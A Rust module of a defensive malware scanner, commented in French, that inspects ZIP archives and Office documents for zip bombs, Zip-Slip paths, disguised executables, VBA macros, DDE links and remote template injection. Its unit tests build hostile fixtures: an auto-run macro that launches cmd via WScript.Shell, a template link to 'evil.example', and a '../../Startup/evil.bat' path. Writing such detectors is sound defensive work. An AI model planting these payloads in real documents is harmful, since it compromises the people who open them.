//! Analyse des archives ZIP et des documents modernes (docx, xlsx, jar, apk…) : contenu, pièges et macros.

use std::io::Read;

use super::content::macro_findings;
use super::kinds::{extension, is_runnable_ext};
use super::model::{Finding, Level};

const MAX_ENTRIES: usize = 20_000;
/// Taille maximale lue pour un projet VBA.
const MAX_MEMBER_READ: u64 = 8 * 1024 * 1024;
/// Taille maximale lue pour un fichier `.rels`.
const MAX_RELS_READ: u64 = 1_000_000;

/// Extensions d'archives (utile pour repérer les archives imbriquées).
fn is_archive_ext(ext: &str) -> bool {
    matches!(ext, "zip" | "rar" | "7z" | "gz" | "tgz" | "iso" | "img" | "jar" | "cab" | "xz" | "bz2")
}

/// Types de documents Office / OpenDocument : une archive ZIP qui n'a aucune raison de contenir un programme.
const DOCUMENT_EXTS: [&str; 9] = ["docx", "xlsx", "pptx", "docm", "xlsm", "pptm", "odt", "ods", "odp"];
/// Conteneurs ZIP légitimes qui embarquent du code (jar, apk) ou des documents.
fn is_container(file_ext: &str) -> bool {
    matches!(file_ext, "jar" | "apk" | "dotm") || DOCUMENT_EXTS.contains(&file_ext)
}

/// Ce que le parcours des éléments d'une archive a relevé ; [`report`] en tire ensuite les constats.
#[derive(Default)]
struct Facts {
    /// Taille totale déclarée après extraction, et taille compressée (pour repérer une archive-bombe).
    declared: u64,
    packed: u64,
    encrypted: usize,
    /// Éléments exécutables ou scripts.
    runnable: Vec<String>,
    /// Faux documents : `facture.pdf.exe`.
    double: Vec<String>,
    /// Archives dans l'archive.
    nested: Vec<String>,
    /// Chemins qui sortent du dossier d'extraction (« Zip-Slip »).
    slip: Vec<String>,
    /// Nom du projet VBA s'il y en a un, et son contenu lu pour y chercher des macros suspectes.
    vba: Option<String>,
    vba_scan: Vec<Vec<u8>>,
    /// Vrai si l'archive a la structure d'un document Office moderne.
    ooxml: bool,
    /// Fichiers `.rels` à examiner (relations vers des ressources externes).
    rels: Vec<String>,
    /// Objets embarqués : (nom, nature) avec nature = « dde », « embedded » ou « activex ».
    embedded: Vec<(String, &'static str)>,
    /// `.rels` qui pointent vers une ressource distante.
    external: Vec<String>,
}

/// Examine une archive ZIP (et les documents Office, qui en sont) sans rien extraire : archive-bombe, chemins piégés (Zip-Slip), programmes déguisés ou cachés, éléments chiffrés, archives imbriquées, macros, liens DDE et objets distants.
pub fn analyze_zip(bytes: &[u8], file_ext: &str) -> Vec<Finding> {
    let mut zip = match zip::ZipArchive::new(std::io::Cursor::new(bytes)) {
        Ok(z) => z,
        Err(e) => {
            return vec![Finding::new(Level::Medium, "Archive illisible", format!("Le fichier annonce une archive ZIP mais ne peut pas être lue ({e}). Corrompue, tronquée ou construite pour tromper les outils."), "Retéléchargez-la ; n'en extrayez rien tant qu'elle n'est pas saine.")];
        }
    };
    let count = zip.len();
    let mut out = vec![Finding::info("Contenu de l'archive", format!("{count} élément(s)."))];
    if count > MAX_ENTRIES {
        out.push(Finding::new(Level::Medium, "Nombre d'éléments démesuré", format!("{count} éléments : l'analyse est limitée aux {MAX_ENTRIES} premiers. Typique d'une archive-bombe."), "Ne l'extrayez pas."));
    }
    let mut facts = scan_entries(&mut zip, file_ext);
    find_external_relations(&mut zip, &mut facts);
    out.extend(report(&facts, file_ext));
    out
}

/// Première passe : parcourt les en-têtes de chaque élément (sans les extraire) et note ce qui est suspect.
fn scan_entries(zip: &mut zip::ZipArchive<std::io::Cursor<&[u8]>>, file_ext: &str) -> Facts {
    let mut facts = Facts::default();
    for i in 0..zip.len().min(MAX_ENTRIES) {
        let Ok(entry) = zip.by_index_raw(i) else { continue };
        let name = entry.name().to_string();
        let (size, encrypted) = (entry.size(), entry.encrypted());
        facts.declared = facts.declared.saturating_add(size);
        facts.packed = facts.packed.saturating_add(entry.compressed_size());
        if encrypted {
            facts.encrypted += 1;
        }
        drop(entry);

        let lower = name.to_lowercase();
        let norm = lower.replace('\\', "/");
        let escapes = norm.starts_with('/') || norm.contains("../") || norm.starts_with("..") || (norm.len() > 2 && norm.as_bytes()[1] == b':');
        if escapes {
            facts.slip.push(name.clone());
        }
        if norm.ends_with('/') {
            continue; // un dossier
        }
        if lower == "[content_types].xml" || lower.starts_with("word/") || lower.starts_with("xl/") || lower.starts_with("ppt/") {
            facts.ooxml = true;
        }
        if lower.ends_with("vbaproject.bin") {
            facts.vba = Some(name);
            if !encrypted && size <= MAX_MEMBER_READ {
                facts.vba_scan.extend(read_member(zip, i, MAX_MEMBER_READ));
            }
            continue;
        }

        let ext = extension(&name);
        if is_runnable_ext(&ext) {
            if has_document_extension_before(&name) {
                facts.double.push(name.clone());
            }
            // Les .class d'un jar ou d'un apk sont normaux : on ne les compte pas comme programmes.
            if !(file_ext == "jar" || file_ext == "apk") || ext != "class" {
                facts.runnable.push(name.clone());
            }
        }
        if is_archive_ext(&ext) && ext != "jar" {
            facts.nested.push(name.clone());
        }
        if lower.ends_with(".rels") && !encrypted && size < MAX_RELS_READ {
            facts.rels.push(name.clone());
        }
        if lower.contains("ddelink") {
            facts.embedded.push((name, "dde"));
        } else if lower.contains("activex") {
            facts.embedded.push((name, "activex"));
        } else if lower.contains("oleobject") || lower.contains("/embeddings/") {
            facts.embedded.push((name, "embedded"));
        }
    }
    facts
}

/// `facture.pdf.exe` : la dernière extension est celle d'un programme, l'avant-dernière celle d'un document.
fn has_document_extension_before(name: &str) -> bool {
    let file = name.rsplit(['/', '\\']).next().unwrap_or(name);
    let parts: Vec<&str> = file.split('.').collect();
    parts.len() >= 3 && matches!(parts[parts.len() - 2].to_lowercase().as_str(), "pdf" | "doc" | "docx" | "xls" | "xlsx" | "jpg" | "jpeg" | "png" | "txt" | "mp3" | "mp4")
}

/// Lit (au plus `limit` octets) le contenu d'un élément ; `None` s'il est illisible.
fn read_member(zip: &mut zip::ZipArchive<std::io::Cursor<&[u8]>>, index: usize, limit: u64) -> Option<Vec<u8>> {
    let mut entry = zip.by_index(index).ok()?;
    let mut buffer = Vec::new();
    entry.by_ref().take(limit).read_to_end(&mut buffer).ok()?;
    Some(buffer)
}

/// Seconde passe : lit les fichiers `.rels` et repère ceux qui pointent vers une ressource distante
/// (modèle ou objet téléchargé à l'ouverture du document, technique d'« injection de modèle »).
fn find_external_relations(zip: &mut zip::ZipArchive<std::io::Cursor<&[u8]>>, facts: &mut Facts) {
    for name in std::mem::take(&mut facts.rels) {
        let Ok(mut entry) = zip.by_name(&name) else { continue };
        let mut text = String::new();
        let _ = entry.by_ref().take(MAX_RELS_READ).read_to_string(&mut text);
        let text = text.to_lowercase();
        let remote = text.contains("targetmode=\"external\"");
        if remote && ["attachedtemplate", "oleobject", "frame", "subdocument"].iter().any(|k| text.contains(k)) {
            facts.external.push(name);
        }
    }
}

/// Transforme les observations en constats lisibles, du plus grave au plus anodin.
fn report(facts: &Facts, file_ext: &str) -> Vec<Finding> {
    let mut out = Vec::new();
    let ratio = facts.declared.checked_div(facts.packed).unwrap_or(0);
    if facts.declared > 4 * 1024 * 1024 * 1024 || (ratio > 200 && facts.declared > 100 * 1024 * 1024) {
        out.push(Finding::new(Level::High, "Archive-bombe probable", format!("Taille déclarée après extraction : {} Mo pour {} Ko compressés (rapport {}×). L'extraire peut saturer le disque.", facts.declared / 1024 / 1024, facts.packed / 1024, ratio), "Ne l'extrayez pas."));
    }
    if let Some(first) = facts.slip.first() {
        out.push(Finding::new(Level::High, "Chemins piégés dans l'archive (Zip-Slip)", format!("Des éléments sortent du dossier d'extraction ou visent un chemin absolu, par exemple « {first} ». Certains outils d'extraction les écriraient n'importe où sur le disque."), "Ne l'extrayez pas avec un outil non mis à jour."));
    }
    if facts.encrypted > 0 {
        out.push(Finding::new(Level::Medium, "Éléments protégés par mot de passe", format!("{} élément(s) chiffré(s) : leur contenu ne peut pas être analysé. Les logiciels malveillants envoyés par courriel utilisent souvent ce procédé pour échapper aux antivirus.", facts.encrypted), "Extrayez-les seulement si vous attendiez ce fichier, puis analysez le résultat."));
    }
    if let Some(first) = facts.double.first() {
        out.push(Finding::new(Level::Critical, "Programme déguisé dans l'archive", format!("« {first} » : fausse extension de document devant une extension de programme."), "Ne l'ouvrez pas."));
    }
    if let Some(first) = facts.runnable.first() {
        if !is_container(file_ext) {
            let shown: Vec<&str> = facts.runnable.iter().take(3).map(String::as_str).collect();
            out.push(Finding::new(Level::Medium, "Programmes ou scripts dans l'archive", format!("{} élément(s) exécutable(s), dont : {}.", facts.runnable.len(), shown.join(", ")), "Extrayez-les dans un dossier séparé, puis analysez-les un à un avant d'en lancer un."));
        } else if DOCUMENT_EXTS.contains(&file_ext) {
            out.push(Finding::new(Level::High, "Programme caché dans un document", format!("Un document Office ne contient jamais de programme, mais celui-ci embarque « {first} »."), "Ne l'ouvrez pas."));
        }
    }
    if let Some(first) = facts.nested.first() {
        out.push(Finding::new(Level::Low, "Archive dans l'archive", format!("« {first} » : les archives imbriquées servent à cacher le contenu aux analyseurs."), "Analysez aussi son contenu une fois extrait."));
    }
    out.extend(macro_report(facts, file_ext));
    if let Some(first) = facts.external.first() {
        out.push(Finding::new(Level::High, "Document qui charge un modèle ou un objet distant", format!("« {first} » désigne une ressource externe : le document télécharge du contenu à l'ouverture (injection de modèle)."), "Ne l'ouvrez pas."));
    }
    if facts.ooxml {
        out.extend(embedded_report(facts));
    }
    out
}

/// Constats sur les macros VBA d'un document Office moderne.
fn macro_report(facts: &Facts, file_ext: &str) -> Vec<Finding> {
    let Some(project) = &facts.vba else {
        let announces_macros = matches!(file_ext, "docm" | "xlsm" | "pptm" | "dotm" | "xlam");
        if announces_macros && facts.ooxml {
            return vec![Finding::info("Format avec macros", "L'extension annonce un document pouvant contenir des macros ; aucune n'a été trouvée.")];
        }
        return Vec::new();
    };
    let found: Vec<Finding> = facts.vba_scan.iter().flat_map(|data| macro_findings(data, "Document Office moderne")).collect();
    if !found.is_empty() {
        return found;
    }
    vec![Finding::new(Level::Medium, "Document Office moderne : contient des macros", format!("Le fichier « {project} » contient du code VBA."), "N'activez les macros que si vous attendiez ce document d'une source de confiance.")]
}

/// Constats sur les liens DDE, objets intégrés et contrôles ActiveX d'un document Office.
fn embedded_report(facts: &Facts) -> Vec<Finding> {
    let count = |kind: &str| facts.embedded.iter().filter(|(_, k)| *k == kind).count();
    let mut out = Vec::new();
    if count("dde") > 0 {
        out.push(Finding::new(Level::High, "Liens DDE dans le document", "DDE permet de lancer une commande depuis un document.", "Ne l'ouvrez pas."));
    }
    if count("embedded") > 0 {
        out.push(Finding::new(Level::Medium, "Objets intégrés au document", format!("{} objet(s) intégré(s) : des fichiers cachés dans le document.", count("embedded")), "Ne double-cliquez sur aucun objet intégré."));
    }
    if count("activex") > 0 {
        out.push(Finding::new(Level::Medium, "Contrôles ActiveX", "Le document embarque des contrôles ActiveX, exploités par d'anciennes attaques.", "N'autorisez pas leur exécution."));
    }
    out
}

/// Archives que l'on ne sait pas ouvrir.
pub fn opaque_archive(label: &str) -> Finding {
    Finding::new(Level::Low, "Contenu non analysé", format!("{label} : le contenu n'a pas été ouvert. Un programme malveillant peut s'y trouver."), "Extrayez l'archive dans un dossier séparé, puis analysez chaque fichier avec cet outil.")
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn build(files: &[(&str, &[u8])]) -> Vec<u8> {
        let mut buf = std::io::Cursor::new(Vec::new());
        {
            let mut w = zip::ZipWriter::new(&mut buf);
            let opts = zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
            for (name, data) in files {
                w.start_file(*name, opts).unwrap();
                w.write_all(data).unwrap();
            }
            w.finish().unwrap();
        }
        buf.into_inner()
    }

    fn has(f: &[Finding], start: &str) -> Option<Level> {
        f.iter().find(|f| f.title.starts_with(start)).map(|f| f.level)
    }

    fn titles(f: &[Finding]) -> Vec<String> {
        f.iter().map(|f| f.title.clone()).collect()
    }

    #[test]
    fn executables_and_double_extensions_in_zip() {
        let z = build(&[("facture.pdf.exe", b"MZ"), ("readme.txt", b"hello"), ("outil.exe", b"MZ")]);
        let f = analyze_zip(&z, "zip");
        assert_eq!(has(&f, "Programme déguisé dans l'archive"), Some(Level::Critical), "{:?}", titles(&f));
        assert_eq!(has(&f, "Programmes ou scripts dans l'archive"), Some(Level::Medium));
    }

    #[test]
    fn a_plain_zip_is_quiet() {
        let z = build(&[("notes.txt", b"hello"), ("photo.jpg", b"jpeg")]);
        let f = analyze_zip(&z, "zip");
        assert!(f.iter().all(|f| f.level == Level::Info), "{:?}", titles(&f));
    }

    #[test]
    fn zip_slip_paths_are_flagged() {
        let z = build(&[("../../Startup/evil.bat", b"x"), ("ok.txt", b"y")]);
        let f = analyze_zip(&z, "zip");
        assert_eq!(has(&f, "Chemins piégés"), Some(Level::High), "{:?}", titles(&f));
    }

    #[test]
    fn nested_archives_are_noted() {
        let inner = build(&[("a.txt", b"x")]);
        let z = build(&[("inner.zip", &inner)]);
        assert_eq!(has(&analyze_zip(&z, "zip"), "Archive dans l'archive"), Some(Level::Low));
    }

    #[test]
    fn office_macros_are_found_inside_modern_documents() {
        let vba = b"_VBA_PROJECT Attribute VB_Name = \"ThisDocument\" Sub Document_Open() CreateObject(\"WScript.Shell\").Run \"cmd\" End Sub";
        let z = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>"), ("word/vbaProject.bin", vba)]);
        let f = analyze_zip(&z, "docm");
        assert_eq!(has(&f, "Document Office moderne : macro qui se lance seule"), Some(Level::Critical), "{:?}", titles(&f));
        let clean = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>")]);
        assert!(analyze_zip(&clean, "docx").iter().all(|f| f.level == Level::Info));
    }

    #[test]
    fn remote_template_injection_is_flagged() {
        let rels = br#"<Relationships><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://evil.example/t.dotm" TargetMode="External"/></Relationships>"#;
        let z = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>"), ("word/_rels/settings.xml.rels", rels)]);
        assert_eq!(has(&analyze_zip(&z, "docx"), "Document qui charge un modèle"), Some(Level::High));
    }

    #[test]
    fn programs_inside_office_documents_are_high() {
        let z = build(&[("[Content_Types].xml", b"<Types/>"), ("word/document.xml", b"<w/>"), ("word/payload.exe", b"MZ")]);
        assert_eq!(has(&analyze_zip(&z, "docx"), "Programme caché dans un document"), Some(Level::High));
    }

    #[test]
    fn broken_zip_is_reported() {
        let mut z = build(&[("a.txt", b"hello world")]);
        z.truncate(z.len() - 10);
        assert_eq!(has(&analyze_zip(&z, "zip"), "Archive illisible"), Some(Level::Medium));
    }
}
